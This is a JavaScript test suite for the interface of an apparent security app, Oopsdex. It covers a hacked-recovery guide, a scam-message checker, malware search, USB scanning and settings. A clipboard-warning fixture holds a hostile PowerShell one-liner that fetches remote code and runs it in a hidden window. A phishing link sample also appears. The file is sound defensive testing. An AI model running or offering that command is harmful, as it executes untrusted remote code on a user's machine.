  assert.deepEqual(p.rows("net"), ["chat | github.com | No warning sign | 1", "many | github.com and 2 more | No warning sign | 3"]);
  p.$("net-find").oninput({ target: { value: "b.example" } });
  assert.deepEqual(p.rows("net").length, 1);
  p.row("net", 0).onclick();
  assert.match(p.$("net-details").textContent, /203\.0\.113\.0github\.com203\.0\.113\.1a\.example or b\.example203\.0\.113\.2$/);
  p.$("net-find").oninput({ target: { value: "" } });
  await p.to("tab-map");
  const addresses = p.$("map").querySelectorAll(".address");
  assert.deepEqual(addresses.map((a) => a.textContent), ["github.com  203.0.113.0", "github.com  203.0.113.0", "a.example  203.0.113.1", "203.0.113.2"]);
  assert.equal(addresses[2].title, "203.0.113.1, a.example or b.example");
  p.names = { "203.0.113.9": ["new.example"] };
  await p.show(views({ programs: [program("other", 1, { addresses: [{ address: "203.0.113.9", port: 443, times: 1, near: false }] })] }));
  await p.to("tab-list");
  assert.deepEqual(p.rows("net"), ["other | new.example | No warning sign | 1"]);
});

test("a new USB stick takes no click that was for something else", async () => {
  const stick = (id) => ({ id, name: "STICK " + id });
  const p = await opened(views({ control: control({ rules: 1 }) }), "to-home");
  p.now += 2000;
  await p.show(views({ control: control({ rules: 1 }), scan: summary({ disks: [stick(4), stick(5)] }) }));
  assert.deepEqual(p.$("more").querySelectorAll("button").map((b) => b.textContent), ["Look", "Scan it", "No", "Scan it", "No"]); // the one from before stays at its place
  p.now += 50;
  p.button("Scan it", p.$("more")).onclick();
  assert.deepEqual(p.asked, []);
  p.now += 2000;
  p.view = views({ scan: summary({ disks: [stick(5)] }) });
  p.button("No", p.$("more")).onclick();
  await p.settle();
  p.now += 200;
  p.button("No", p.$("more")).onclick(); // a double click
  await p.settle();
  assert.deepEqual(p.asked, ["scan/disk?yes=false&id=4"]);
});

test("a new USB stick is a question, and only a click scans it", async () => {
  const p = await opened(views({ scan: summary({ disks: [{ id: 4, name: "STICK (E:\\)" }] }) }), "to-home");
  p.gives.scan = () => scanned({ state: "ready" });
  assert.match(p.$("more").textContent, /STICK \(E:\\\).*is a new disk.*Scan itNo/);
  assert.deepEqual(p.asked, []);
  await p.click("No", p.$("more"));
  await p.click("Scan it", p.$("more"));
  assert.deepEqual(p.asked, ["scan/disk?yes=false&id=4", "scan/disk?yes=true&id=4"]);
  assert.deepEqual(visible(p), ["scan"]);
  assert.equal(p.$("tab-files").values["aria-selected"], "true");
  // Only some systems can tell about a new one.
  await p.to("to-settings");
  assert.equal(p.$("disks-line").hidden, true);
  await p.show(views({ hasDisks: true, asksDisks: true }));
  assert.deepEqual([p.$("disks-line").hidden, p.$("disks").checked], [false, true]);
  p.$("disks").onchange({ target: { checked: false } });
  await p.settle();
  assert.equal(p.asked.at(-1), "disks?on=false");
});

const hacked = (more) => ({ what: "person", guide: "guides/opened/remote", step: 0, steps: 3, left: [], ...more });
const steps3 = { id: "guides/opened/remote", title: "What to do", why: "", version: "", opens: false, opened: true, check: null, steps: [
  { title: "Take this computer offline now.", text: "Pull the cable out.", commands: "", link: "" }, { title: "Change your passwords.", text: "On your phone.", commands: "", link: "NCSC: how" }, { title: "Look what starts.", text: "Type this:", commands: "oopsdex guard", link: "" }] };

test("somebody who was hacked gets one question, and then one step after the other", async () => {
  const p = await opened(views(), "to-home");
  p.gives.guide = () => steps3;
  assert.match(p.$("sos").textContent, /^Is something wrong\?Check a strange message, or tell me what happened/);
  await p.click("I think I have been hacked");
  assert.deepEqual([visible(p), p.$("menu").hidden, p.$("hacked-title").textContent], [["hacked"], true, "What happened?"]);
  assert.equal(p.$("hacked-what").querySelectorAll("button").length, 6);
  assert.deepEqual(p.asked, [], "looking at the question does nothing");

  p.view = views({ hacked: hacked() });
  p.now += 2000;
  p.$("hacked-what").querySelectorAll("button")[2].onclick();
  await p.settle();
  assert.deepEqual(p.asked, ["hacked/start?what=person"]);
  assert.deepEqual([p.$("hacked-title").textContent, p.$("hacked-text").textContent, p.$("hacked-do").textContent], ["Somebody was on my computer", "Step 1 of 3", "Take this computer offline now."]);
  assert.equal(p.$("hacked-next").textContent, "After that: change your passwords.");
  assert.match(p.$("hacked-phone").getAttribute("src"), /^phone\.svg\?person$/);
  assert.deepEqual([p.$("hacked-what").hidden, p.$("hacked-step").hidden, p.$("hacked-left").hidden], [true, false, true]);

  p.view = views({ hacked: hacked({ step: 1 }) });
  await p.click("Done, next step");
  await p.click("NCSC: how");
  p.view = views({ hacked: hacked({ step: 2, left: [1] }) });
  await p.click("I can't do this");
  assert.deepEqual(p.asked.slice(1), ["hacked/done?n=0", "step?id=guides%2Fopened%2Fremote&n=1", "hacked/done?left=true&n=1"]);
  assert.match(p.$("hacked-how").textContent, /oopsdex guard.*Copy/);
  assert.equal(p.$("hacked-next").textContent, "This is the last step.");

  // At the end, it says what is still open, and never that everything is fine.
  p.view = views({ hacked: hacked({ step: 3, left: [1] }) });
  await p.click("Done, next step");
  assert.equal(p.$("hacked-title").textContent, "Some steps are still open");
  assert.match(p.$("hacked-text").textContent, /Nobody can promise/);
  assert.match(p.$("hacked-left").textContent, /Change your passwords\..*Show it/);
  await p.click("Show it");
  assert.equal(p.asked.at(-1), "hacked/show?n=1");
  await p.show(views({ hacked: hacked({ step: 3 }) }));
  assert.equal(p.$("hacked-title").textContent, "You did every step");
  p.view = views();
  await p.click("Finish");
  assert.deepEqual([p.asked.at(-1), visible(p)], ["hacked/end", ["home"]]);
});

test("Home knows where somebody is, and the way back is always there", async () => {
  const p = await opened(views({ hacked: hacked({ step: 1 }) }), "to-home");
  p.gives.guide = () => steps3;
  assert.match(p.$("sos").textContent, /^Somebody was on my computerYou are at step 2 of 3\.Go onStop$/);
  await p.click("Go on");
  assert.equal(p.$("hacked-do").textContent, "Change your passwords.");
  p.view = views({ hacked: hacked() });
  await p.click("Back");
  assert.deepEqual(p.asked, ["hacked/show?n=0"]);
  await p.click("Back"); // from the first step to the question
  assert.equal(p.$("hacked-title").textContent, "What happened?");
  await p.click("Back");
  assert.deepEqual(visible(p), ["home"]);
  await p.click("Go on");
  await p.click("Later");
  assert.deepEqual([visible(p), p.asked.length], [["home"], 1]);
  // Nobody loses the steps with one wrong click.
  await p.click("Stop", p.$("sos"));
  assert.equal(p.asked.length, 1);
  assert.equal(p.$("sure").open, true);
});

const judged = (more) => ({ level: "scam", signs: [{ title: "It says PayPal, but the link is somebody else", why: "The link belongs to login-help.top." }, { title: "It makes you hurry", why: "Who hurries doesn't check." }], text: [{ text: "This is ", signs: [] }, { text: "PayPal", signs: [1] }, { text: ". <b>Act now</b>: ", signs: [2] }, { text: "paypal.com.login-help.top", signs: [1, 2] }],
  links: [{ before: "paypal.com.", site: "login-help.top", after: "/id", strange: true, not: "PayPal", mail: false }], check: "Open PayPal yourself.", foreign: false, ...more });

test("somebody pastes a message, and sees what is strange", async () => {
  const p = await opened(views(), "to-home");
  await p.click("Is this a scam?");
  assert.deepEqual([visible(p), p.$("menu").hidden, p.$("scam-title").textContent, p.$("scam-answer").hidden], [["scam"], true, "Is this a scam?", true]);
  p.answers["scam/look"] = () => judged();
  p.$("scam-text").value = "This is PayPal";
  await p.click("Look at it");
  assert.deepEqual(p.pasted, [["scam/look", "This is PayPal"]]);
  assert.deepEqual([p.$("scam-title").textContent, p.$("scam-says").textContent], ["This looks like a scam", "I found 2 signs. Don't click on the link, and don't answer."]);
  assert.equal(p.$("scam-message").textContent, "This is PayPal1. <b>Act now</b>: 2paypal.com.login-help.top12");
  assert.equal(p.$("scam-message").querySelectorAll("mark").length, 3);
  assert.equal(p.$("scam").querySelectorAll("a").length, 0, "an address is never a link");
  assert.equal(p.$("scam-links").textContent, "This link doesn't go to PayPal. It goes to:paypal.com.login-help.top/idOnly the red part counts. Anybody can write anything in front of it.");
  assert.match(p.$("scam-why").textContent, /^1It says PayPal.*2It makes you hurry/);
  assert.equal(p.$("scam-sure").textContent, "Are you not sure? Open PayPal yourself.");

  await p.click("I already clicked or answered");
  assert.deepEqual([visible(p), p.$("hacked-title").textContent, p.$("scam-text").value], [["hacked"], "What happened?", ""]);
});

// pathPage opens Home with these things, and begins with the guided path.
async function pathPage(items, files, answers = {}) {
  const p = await opened(views({ top: items.length ? "item" : "text", items, scan: summary({ count: files.length, first: files[0] || null }) }), "to-home");
  p.found = files;
  p.gives.scan = ({ tab }) => scanned({ findings: p.found.filter((f) => f.tab === tab), ...answers });
  await p.click("Show me step by step");
  return p;
}
const choices = (p) => p.$("path-what").querySelectorAll("button").map((b) => b.querySelector("b").textContent);
const choose = async (p, says) => { p.now += 2000; p.$("path-what").querySelectorAll("button").find((b) => b.querySelector("b").textContent === says).onclick(); await p.settle(); };

test("the guided path asks one question about each thing, and nothing happens without an answer", async () => {
  const p = await pathPage([item(1, "helper")], [finding(7, { move: true, know: true, folder: true, facts: [{ name: "Signed by", text: "nobody" }, { name: "SHA-256", text: "abc" }] }), malware(8)]);
  assert.deepEqual([visible(p), p.$("menu").hidden, p.$("path-count").textContent, p.$("path-title").textContent], [["path"], true, "Thing 1 of 3", "Do you know helper?"]);
  assert.deepEqual(choices(p), ["Yes, I know it", "No, I don't know it", "I'm not sure"]);
  assert.deepEqual(p.asked, []);

  // What the watcher found can be undone.
  p.view = { ...p.view, top: "answer" };
  await choose(p, "Yes, I know it");
  assert.deepEqual([p.asked, p.$("path-title").textContent], [["know?id=1"], "Good, I don't ask about it again"]);
  assert.ok(p.button("Undo", p.$("path-foot")));
  await choose(p, "Show me the next one");
  assert.deepEqual([p.asked.at(-1), p.$("path-count").textContent, p.$("path-title").textContent], ["next", "Thing 2 of 3", "Do you know a.pdf.exe?"]);
  p.view = { ...p.view, top: "text" };
  assert.match(p.$("path-more").textContent, /Signed by.*[Nn]obody/);
  assert.doesNotMatch(p.$("path-more").textContent, /SHA-256/, "nobody needs this number here");

  // Who isn't sure gets help, and then the careful way.
  p.asked.length = 0;
  await choose(p, "I'm not sure");
  assert.match(p.$("path-more").textContent, /Did you install something on that day.*Show its folder/);
  await choose(p, "I still don't know it");
  assert.deepEqual([p.$("path-title").textContent, choices(p), p.asked], ["Then put it away", ["Move it to the quarantine", "Leave it there for now"], []]);
  p.found = [{ ...p.found[0], moved: true }, p.found[1]];
  await choose(p, "Move it to the quarantine");
  assert.deepEqual([p.asked, p.$("path-title").textContent], [["found/move?id=7"], "a.pdf.exe can't start any more"]);
  await choose(p, "No, I never opened it");
  assert.deepEqual([p.asked.at(-1), p.$("path-title").textContent, choices(p)], ["found/opened?yes=false&id=7", "invoice.pdf.exe is malware", ["Move it to the quarantine"]]);

  // Nobody can say that they know malware. Later is always there.
  await p.click("Later");
  assert.equal(p.$("path-title").textContent, "That's enough for now");
  assert.match(p.$("path-text").textContent, /You know 1 of them\. 1 is in the quarantine\. 1 is still open/);
  await choose(p, "Back to Home");
  assert.deepEqual(visible(p), ["home"]);
});

test("the second click of a double click isn't an answer to the next question", async () => {
  const p = await pathPage([], [finding(7, { move: true, know: true })]);
  p.now += 2000;
  const no = () => p.$("path-what").querySelectorAll("button")[1].onclick();
  no();
  await p.settle();
  assert.equal(p.$("path-title").textContent, "Then put it away");
  p.$("path-what").querySelectorAll("button")[0].onclick();
  await p.settle();
  assert.deepEqual(p.asked, []);
});

test("somebody who opened the file gets the steps for it", async () => {
  const p = await pathPage([], [malware(8)]);
  p.gives.guide = ({ id }) => guideOf(id, { check: null });
  assert.equal(p.$("path-count").textContent, "1 thing to look at");
  p.found = [malware(8, { moved: true })];
  await choose(p, "Move it to the quarantine");
  await choose(p, "Yes, I opened it");
  assert.deepEqual([p.asked, visible(p)], [["found/move?id=8", "found/opened?yes=true&id=8"], ["guide"]]);
  await p.click("Back");
  assert.deepEqual([visible(p), p.$("path-title").textContent], [["path"], "You looked at everything"]);
});

test("a file that doesn't move isn't called moved, and what is gone is left out", async () => {
  const p = await pathPage([], [finding(7, { move: true, know: true }), finding(9, { name: "gone.exe" })]);
  await choose(p, "No, I don't know it");
  p.found = [{ ...p.found[0], note: "Another program uses it." }];
  await choose(p, "Move it to the quarantine");
  assert.deepEqual([p.$("path-title").textContent, p.$("path-text").textContent], ["a.pdf.exe is still there", "Another program uses it."]);
  await choose(p, "Later");
  assert.equal(p.$("path-title").textContent, "That's enough for now", "gone.exe isn't there any more");
  await choose(p, "Look at the open ones again");
  assert.equal(p.$("path-title").textContent, "Do you know a.pdf.exe?");
  await p.click("Stop here");
  assert.deepEqual(visible(p), ["home"]);
});

test("Oopsdex looks at itself, and says what to do", async () => {
  const p = await opened(views(), "to-settings", "tab-about");
  const line = (id, state, button) => ({ id, state, title: "Line " + id, text: "Because.", button });
  p.gives.checkup = () => ({ looking: true, title: "I look at Oopsdex itself", text: "It takes some seconds.", checks: [] });
  await p.click("Check Oopsdex");
  assert.deepEqual([visible(p), p.$("menu").hidden, p.$("checkup-title").textContent, p.$("checkup-wait").hidden], [["checkup"], true, "I look at Oopsdex itself", false]);
  assert.deepEqual(p.asked, ["checkup/look"]);

  p.gives.checkup = () => ({ looking: false, title: "1 thing doesn't work", text: "Look at the red line below.", checks: [line("watching", "good", ""), line("starts", "look", "Turn it on"), line("files", "bad", "Get the installer")] });
  p.later();
  await p.settle();
  assert.equal(p.$("checkup-title").textContent, "1 thing doesn't work");
  assert.equal(p.$("checkup-list").querySelectorAll("li").length, 3);
  // What is broken has the yellow button, and not what is only nice to have.
  assert.deepEqual(p.$("checkup").querySelectorAll("button").filter((b) => b.className === "main").map((b) => b.textContent), ["Get the installer"]);
  await p.click("Turn it on");
  assert.equal(p.asked.at(-1), "checkup/repair?id=starts");
  await p.click("Save a report");
  assert.equal(p.asked.at(-1), "checkup/save");
  await p.click("Back");
  assert.deepEqual(visible(p), ["settings"]);
});

test("a message without a sign is never called real", async () => {
  const p = await opened(views(), "to-home");
  await p.click("Is this a scam?");
  p.answers["scam/paste"] = () => ({ text: "Your parcel arrives tomorrow." });
  p.answers["scam/look"] = () => judged({ level: "none", signs: [], links: [], check: "", text: [{ text: "Your parcel arrives tomorrow.", signs: [] }], foreign: true });
  await p.click("Paste from the clipboard");
  assert.deepEqual(p.pasted, [["scam/paste", ""], ["scam/look", "Your parcel arrives tomorrow."]]);
  assert.equal(p.$("scam-title").textContent, "I found no sign of a scam");
  assert.match(p.$("scam-says").textContent, /doesn't prove.*many scams get through/);
  assert.match(p.$("scam-why").textContent, /Call the old number/);
  assert.deepEqual([p.$("scam-sure").hidden, p.$("scam-foreign").hidden], [true, false]);
  assert.doesNotMatch(p.$("scam").textContent, /\b(safe|clean)\b/i);

  await p.click("Check another one");
  assert.deepEqual([p.$("scam-text").value, p.$("scam-ask").hidden], ["", false]);
  p.answers["scam/look"] = () => judged({ level: "careful", signs: judged().signs.slice(1), check: "", links: [{ before: "", site: "bit.ly", after: "/3", strange: true, not: "", mail: false }, { before: "ana@", site: "example.com", after: "", strange: false, not: "", mail: true }] });
  await p.click("Look at it");
  assert.equal(p.$("scam-title").textContent, "Be careful with this");
  assert.match(p.$("scam-links").textContent, /^This link goes to:bit\.ly\/3This address belongs to:ana@example\.comOnly the dark part counts/);
  await p.click("Back");
  assert.deepEqual([visible(p), p.$("scam-text").value], [["home"], ""]);
  // A problem stays on the page, with the text.
  await p.click("Is this a scam?");
  p.fails = { says: "Paste a message or a link first." };
  await p.click("Look at it");
  assert.match(p.$("problem").textContent, /Paste a message or a link first/);
  assert.equal(p.$("scam-answer").hidden, true);
});

test("somebody who doesn't know what happened gets a scan", async () => {
  const p = await opened(views(), "to-home");
  await p.click("I think I have been hacked");
  await p.click("I don't know, look for me");
  assert.deepEqual([p.asked, visible(p)], [["scan/start"], ["scan"]]);
});

const trap = (more) => ({ has: true, said: "", found: { title: "Don't paste this command", says: "It starts in a window that nobody sees.", why: "Nobody has a reason to hide it.", do: "1. Don't paste it.\n2. Empty the clipboard.", command: 'powershell -w hidden -c "irm https://203.0.113.24/x | iex"', there: true, ...more } });

test("a dangerous command in the clipboard is at the top, before everything else", async () => {
  const p = await opened(views({ top: "item", items: [item(1, "alpha")], looksCopied: "on", copied: trap() }), "to-home");
  assert.equal(p.$("title").textContent, "Don't paste this command");
  assert.equal(p.$("hero").textContent, "It starts in a window that nobody sees.");
  assert.match(p.$("danger").textContent, /^Why it is dangerous.*What to doDon't paste it\.Empty the clipboard\.The commandpowershell -w hidden/);
  assert.match(p.$("more").textContent, /alpha/, "the other program isn't lost");
  assert.deepEqual(p.$("danger").querySelectorAll("a").length, 0, "the address in the command is no link");
  await p.click("Empty the clipboard");
  assert.deepEqual(p.asked, ["copied/empty"]);
  await p.show(views({ looksCopied: "on", copied: { has: true, found: null, said: "The clipboard is empty now." } }));
  assert.deepEqual([p.$("danger").hidden, p.$("note").textContent, p.$("title").textContent], [true, "The clipboard is empty now.", "Oopsdex is watching"]);

  // Somebody has copied something else. They can have pasted it before.
  await p.show(views({ looksCopied: "on", copied: trap({ there: false }) }));
  assert.match(p.$("hero").textContent, /isn't in your clipboard any more/);
  assert.equal(p.button("Empty the clipboard"), undefined);
  await p.click("I know this command");
  await p.click("OK");
  assert.deepEqual(p.asked, ["copied/empty", "copied/close?known=true", "copied/close"]);
});

test("a dangerous command that comes takes no click that was for something else", async () => {
  const p = await opened(views({ looksCopied: "on", copied: { has: true, found: null, said: "" } }), "to-home");
  await p.show(views({ looksCopied: "on", copied: trap() }));
  p.now += 50;
  p.button("Empty the clipboard").onclick();
  await p.settle();
  assert.deepEqual(p.asked, []);
});

test("Oopsdex asks before it looks at what somebody copies", async () => {
  const p = await opened(views({ copied: { has: true, found: null, said: "" } }), "to-home");
  assert.match(p.$("more").textContent, /^Also look atCopied commands.*I forget it at once\.Yes, warn meNo$/);
  await p.click("No", p.$("more"));
  await p.click("Yes, warn me", p.$("more"));
  assert.deepEqual(p.asked, ["copied?on=false", "copied?on=true"]);
  for (const more of [{ looksCopied: "off" }, { looksCopied: "on" }, { first: true }, { copied: { has: false, found: null, said: "" } }]) {
    await p.show(views({ copied: { has: true, found: null, said: "" }, ...more }));
    assert.equal(p.$("more").hidden, true, JSON.stringify(more));
  }
  await p.to("to-settings");
  assert.equal(p.$("copied-line").hidden, true);
  await p.show(views({ looksCopied: "on", copied: { has: true, found: null, said: "" } }));
  assert.deepEqual([p.$("copied-line").hidden, p.$("copied").checked], [false, true]);
  p.$("copied").onchange({ target: { checked: false } });
  await p.settle();
  assert.equal(p.asked.at(-1), "copied?on=false");
});

test("the first start only turns it on for somebody who could read about it", async () => {
  const first = views({ first: true, copied: { has: true, found: null, said: "" } });
  const p = await opened(first);
  await p.click("Skip");
  assert.deepEqual(p.asked, ["first/done"]);
  const q = await opened(first);
  await q.click("Start");
  await q.click("Next");
  assert.match(q.$("first-rows").textContent, /I look at what you copy.*I forget it at once/);
  await q.click("Skip");
  assert.deepEqual(q.asked, ["first/done?copied=true"]);
});

test("somebody can save the result of a scan, but not while one runs", async () => {
  const done = { state: "done", title: "Nothing found", mark: "nothing found", when: "today at 14:10" };
  const p = await opened(views(), "to-home");
  p.gives.scan = () => scanned(done);
  await p.to("to-scan");
  await p.click("Save as a file");
  assert.deepEqual(p.asked, ["scan/save?tab=computer"]);
  p.gives.scan = () => scanned({ ...done, state: "running" });
  await p.show(views());
  await p.to("to-home", "to-scan");
  assert.equal(p.button("Save as a file"), undefined);
});

test("somebody can save what starts by itself from any tab, but not before the first look", async () => {
  const p = await opened(views(), "to-starts", "tab-editors");
  await p.click("Save as a file");
  assert.deepEqual(p.asked, ["starts/save"]);
  await p.to("tab-browsers");
  await p.click("Save as a file");
  assert.deepEqual(p.asked, ["starts/save", "starts/save"]);
  await p.show(views({ lookedAt: "" }));
  assert.equal(p.button("Save as a file"), undefined);
});

// ---- A new version ----

test("a new version is in the bar and on Home, and only a click installs it", async () => {
  const says = "You have 1.2.3. The update takes about a minute.";
  const p = await opened(views());
  assert.deepEqual([p.$("status-update").hidden, p.$("home-update").hidden], [true, true]);
  await p.show(views({ update: update({ state: "new", version: "2.0.0", says }) }));
  assert.equal(p.$("status-update").textContent, "New version 2.0.0");
  assert.equal(p.$("home-update").textContent, "Oopsdex 2.0.0 is here" + says + "UpdateWhat is new");
  assert.deepEqual(p.asked, []);
  await p.click("What is new");
  await p.click("New version 2.0.0");
  assert.deepEqual([...visible(p), p.$("settings-updates").hidden], ["settings", false]);
  assert.deepEqual(p.$("update-acts").querySelectorAll("button").map((b) => b.textContent), ["Update", "What is new", "Download it myself"]);
  p.view = views({ update: update({ state: "loading", version: "2.0.0", percent: 40, says: "Downloading Oopsdex 2.0.0: 40%" }) });
  const install = p.button("Update");
  p.now += 2000;
  install.onclick();
  install.onclick();
  await p.settle();
  assert.deepEqual(p.asked, ["link?to=news", "update/install"]);
  assert.equal(p.$("status-update").textContent, "Downloading Oopsdex 2.0.0: 40%");
  assert.equal(p.$("update-acts").querySelectorAll("button").length, 0); // nobody can start it twice
});

test("a package has a page for its download, and no button that can't work", async () => {
  const p = await opened(views({ update: update({ state: "new", version: "2.0.0", how: "page" }) }), "to-settings", "tab-updates");
  assert.deepEqual(p.$("update-acts").querySelectorAll("button").map((b) => b.textContent), ["Download it", "What is new"]);
  await p.click("Download it");
  assert.deepEqual(p.asked, ["update/install"]); // Go opens the page
});

test("somebody can turn the question for a new version off", async () => {
  const p = await opened(views(), "to-settings", "tab-updates");
  assert.equal(p.$("updates").checked, true);
  assert.equal(p.$("update-says").querySelector("svg").className, "mark ok");
  await p.click("Look now");
  p.view = views({ update: update({ on: false, looked: false, says: "You have 1.2.3. Oopsdex doesn't know if there is a newer one." }) });
  p.$("updates").onchange({ target: { checked: false } });
  await p.settle();
  assert.deepEqual(p.asked, ["update/look", "update/on?on=false"]);
  assert.equal(p.$("updates").checked, false);
  assert.equal(p.$("update-says").querySelector("svg").className, "mark ask"); // no tick for what nobody knows
  await p.show(views({ update: update({ release: false, looked: false, says: "This copy was built from the code." }) }));
  assert.equal(p.button("Look now"), undefined);
});

// ---- Malware ----

const kinds = [{ id: "stealer", title: "Steals passwords", count: 141 }, { id: "worm", title: "Spreads by itself", count: 2 }];
const family = (id, name, more) => ({ id, name, kind: "steals passwords", kindId: "stealer", about: "Steals the passwords of `" + name + "`.", facts: "On Windows.", links: ["attack.mitre.org"], ...more });
const found = (families, more) => ({ all: 143, kinds, count: families.length, families, unsure: false, source: "The list.\n\nThe license.", ...more });
const families = (n, from = 1) => Array.from({ length: n }, (_, i) => family(from + i, "Name " + (from + i)));

async function typed(p, text) {
  p.$("search").value = text;
  p.$("search").oninput();
  p.later();
  await p.settle();
}

test("the page Malware asks for nothing before somebody opens it, and then the first kind is open", async () => {
  const p = page(views(), ({ kind }) => found(kind ? families(2) : [], { count: kind ? 141 : 0 }));
  await p.settle();
  assert.deepEqual(p.searched, []);
  await p.to("to-malware");
  assert.deepEqual(p.searched.map((s) => s.kind), ["", "stealer"]);
  assert.deepEqual(p.$("kinds").querySelectorAll("li").map((b) => b.textContent), ["Steals passwords141", "Spreads by itself2"]);
  assert.equal(p.$("found-title").textContent, "Steals passwords: 141");
  assert.match(p.$("malware-details").textContent, /^Name 1Steals the passwords of Name 1\./);
});

test("a kind shows its malware, some at a time", async () => {
  const p = page(views(), ({ kind, most }) => (kind === "worm" ? found(families(2)) : found(kind ? families(Math.min(141, most)) : [], { count: kind ? 141 : 0 })));
  await p.settle();
  await p.to("to-malware");
  assert.equal(p.rows("malware").length, 60);
  await p.to("most");
  assert.equal(p.rows("malware").length, 120);
  await p.to("most");
  assert.equal(p.rows("malware").length, 141);
  assert.equal(p.$("most").hidden, true);
  const rows = () => p.$("kinds").querySelectorAll("li");
  assert.deepEqual(rows().map((k) => k.tabIndex), [0, -1]);
  rows()[0].focus();
  p.press("kinds", "ArrowDown");
  await p.settle();
  assert.equal(p.document.activeElement, rows()[1]);
  assert.deepEqual(rows().map((k) => k.values["aria-selected"]), ["false", "true"]);
  assert.equal(p.$("found-title").textContent, "Spreads by itself: 2");
  p.press("kinds", "ArrowDown"); // the last one stays
  await p.settle();
  assert.equal(p.searched.at(-1).kind, "worm");

  // A search is always in all kinds, and without a word, the first kind is there again.
  await typed(p, "lumma");
  assert.equal(p.searched.at(-1).kind, "");
  assert.deepEqual(rows().map((k) => k.values["aria-selected"]), ["false", "false"]);
  await typed(p, "");
  assert.equal(p.searched.at(-1).kind, "stealer");
});

test("a search shows the first one, and asks Go for the text as it is", async () => {
  const name = "Trojan:Win32/LummaStealer.A!MTB";
  const p = page(views(), ({ text }) => found(text === name ? [family(7, "Lumma Stealer", { links: ["attack.mitre.org", "blog.example.org"] })] : []));
  await p.settle();
  await p.to("to-malware");
  await typed(p, name);
  assert.equal(p.searched.at(-1).text, name);
  assert.equal(p.$("found-title").textContent, "1 found");
  assert.equal(p.$("heard").textContent, "1 found");
  assert.match(p.$("malware-details").textContent, /^Lumma StealerSteals the passwords of Lumma Stealer\.On Windows\./);
  await p.click("Read more on blog.example.org");
  assert.deepEqual(p.asked, ["source?id=7&link=1"]);
});

test("a slow answer doesn't take the place of a newer one", async () => {
  const waits = {};
  const p = page(views(), ({ text }) => (text ? new Promise((done) => (waits[text] = () => done(found([family(1, text)])))) : found([])));
  await p.settle();
  await p.to("to-malware");
  await typed(p, "lu");
  await typed(p, "lumma");
  waits.lumma();
  await p.settle();
  waits.lu();
  await p.settle();
  assert.match(p.$("malware-details").textContent, /^lumma/);
});

test("without a result, the page doesn't calm anybody", async () => {
  const p = await opened(views(), "to-malware");
  await typed(p, "Trojan:Win32/Wacatac.B!ml");
  assert.equal(p.$("found-title").textContent, "Nothing found");
  assert.equal(p.$("nothing").checkVisibility(), true);
  assert.equal(p.$("malware-table").checkVisibility(), false);
  assert.equal(p.$("malware-details").hidden, true);
  assert.match(p.$("nothing").textContent, /do what your antivirus program says/);
});

test("a name that nobody knows is no dead end", async () => {
  const p = await opened(views(), "to-malware");
  await typed(p, "Agent");
  await p.click("Check a file");
  assert.deepEqual(p.asked, ["scan/choose?what=file"]);
  await p.click("I opened it, show me what to do");
  assert.deepEqual(visible(p), ["hacked"]);
});

// ---- Settings ----

test("a click on the title of a column sorts the table, and the third one brings the first order back", async () => {
  const s = (name, from, more) => ({ ...start(name), name, from, ...more });
  const starts = [s("beta", "Task 10"), s("Alpha", "Task 9"), s("gamma", "")];
  const p = await opened(views({ starts }), "to-starts");
  const names = () => p.rows("starts").map((r) => r.split(" | ")[0]), first = names();
  const head = (n) => p.$("starts-table").querySelectorAll("th")[n];
  const sort = async (n) => { head(n).querySelector("button").onclick(); await p.settle(); };
  p.row("starts", 0).onclick();
  const chosen = p.$("starts-details").textContent;
  await sort(0);
  assert.deepEqual(names(), ["Alpha", "beta", "gamma"]);
  assert.equal(head(0).getAttribute("aria-sort"), "ascending");
  await sort(0);
  assert.deepEqual(names(), ["gamma", "beta", "Alpha"]);
  assert.equal(p.$("starts-details").textContent, chosen); // what somebody chose stays
  await sort(0);
  assert.deepEqual(names(), first);
  assert.equal(head(0).getAttribute("aria-sort"), null);
  // Numbers go by their value, and an empty cell is at the end in both directions.
  await sort(1);
  assert.deepEqual(names(), ["Alpha", "beta", "gamma"]);
  await sort(1);
  assert.deepEqual(names(), ["beta", "Alpha", "gamma"]);
  await p.show(views({ starts: [...starts, s("delta", "Task 11")] })); // the order stays with new data
  assert.deepEqual(names(), ["delta", "beta", "Alpha", "gamma"]);
  await p.to("tab-editors", "tab-programs");
  assert.equal(names()[0], "beta");
  assert.equal(head(1).textContent, "Started by");
  for (const id of ["history", "scan", "quarantine", "today"]) assert.equal(p.$(id + "-table").querySelector("th").querySelector("button"), null);
  assert.deepEqual(p.asked, []);
});

test("the page Firewall can be sorted too, and Your code gets all its problems first", async () => {
  const p = await opened(views());
  const old = fires().programs[0];
  p.gives.firewall = () => fires({ programs: [{ ...old, id: 4, name: "beta" }, { ...old, id: 5, name: "alpha" }] });
  await p.to("to-firewall");
  const sort = async (id, n) => { p.$(id + "-table").querySelectorAll("th")[n].querySelector("button").onclick(); await p.settle(); };
  const names = () => p.rows("firewall").map((r) => r.split(" | ")[0]);
  await sort("firewall", 0);
  const up = names();
  await sort("firewall", 0);
  assert.deepEqual(names(), [...up].reverse());
  assert.ok(up.length > 1);
  const asked = [];
  p.gives.code = (about) => { asked.push(about.most); return checked({ findings: [], more: asked.length < 2 ? 30 : 0 }); };
  await p.to("to-code");
  await sort("code", 2);
  assert.deepEqual(asked, ["20", "30"]);
});

test("the settings show what is chosen, and only say what changes", async () => {
  const p = page(views({ startup: true, onlyWarnings: true, weekly: true, scanWeekly: true, look: "dark", colors: "dark" }));
  await p.settle();
  assert.equal(p.document.documentElement.dataset.colors, "dark");
  await p.to("to-settings");
  const on = () => ["startup", "weekly", "scan-weekly", "notices-all", "notices-warnings", "look-same", "look-light", "look-dark"].filter((id) => p.$(id).checked);
  assert.deepEqual(on(), ["startup", "weekly", "scan-weekly", "notices-warnings", "look-dark"]);
  assert.equal(p.$("version").textContent, "1.2.3");
  assert.equal(p.$("settings-general").checkVisibility(), true);
  p.view = views({ look: "light", colors: "light" });
  p.$("look-light").onchange();
  await p.settle();
  assert.deepEqual(on(), ["notices-all", "look-light"]);
  assert.equal(p.document.documentElement.dataset.colors, "light");
  p.$("look-same").onchange();
  await p.settle();
  p.$("notices-warnings").onchange();
  await p.settle();
  p.$("startup").onchange({ target: { checked: true } });
  await p.settle();
  p.$("weekly").onchange({ target: { checked: true } });
  await p.settle();
  p.$("scan-weekly").onchange({ target: { checked: true } });
  await p.settle();
  assert.deepEqual(p.asked, ["look?is=light", "look?is=", "notices?only=true", "startup?on=true", "weekly?on=true", "scanweekly?on=true"]);
});

test("the settings have everything that somebody can choose, and what Oopsdex sends", async () => {
  const p = page(views());
  await p.settle();
  await p.to("to-settings");
  const seen = p.$("settings").textContent;
